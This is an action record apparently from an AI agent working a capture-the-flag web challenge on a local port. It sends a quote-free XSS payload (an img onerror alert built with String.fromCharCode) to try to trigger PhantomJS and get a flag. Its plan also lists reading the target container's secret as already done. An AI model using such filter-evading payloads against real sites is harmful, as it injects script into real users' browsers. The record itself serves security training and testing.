# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用无双引号payload触发XSS

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 预期PhantomJS触发alert并返回flag或Oops响应","directly_call_identifier":"test_noquote_xss_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\":\"http://127.0.0.1:32798/page\",\"method\":\"GET\",\"query-params\":\"name=\u003cimg src=x onerror=alert(String.fromCharCode(88,83,83))\",\"redirect-times\":0,\"show-request\":\"yes\",\"timeout\":15,\"keyword\":\"flag\"}","human_readable_thought":"用无双引号payload触发XSS","identifier":"test_noquote_xss_payload","next_movements":[{"id":"capture_success_flag_response","op":"doing"},{"id":"read_target_container_secret","op":"done"},{"id":"try_post_or_alt_params","op":"skip"},{"id":"try_alert_xss_with_dialog","op":"skip"}],"server_name":""}
```

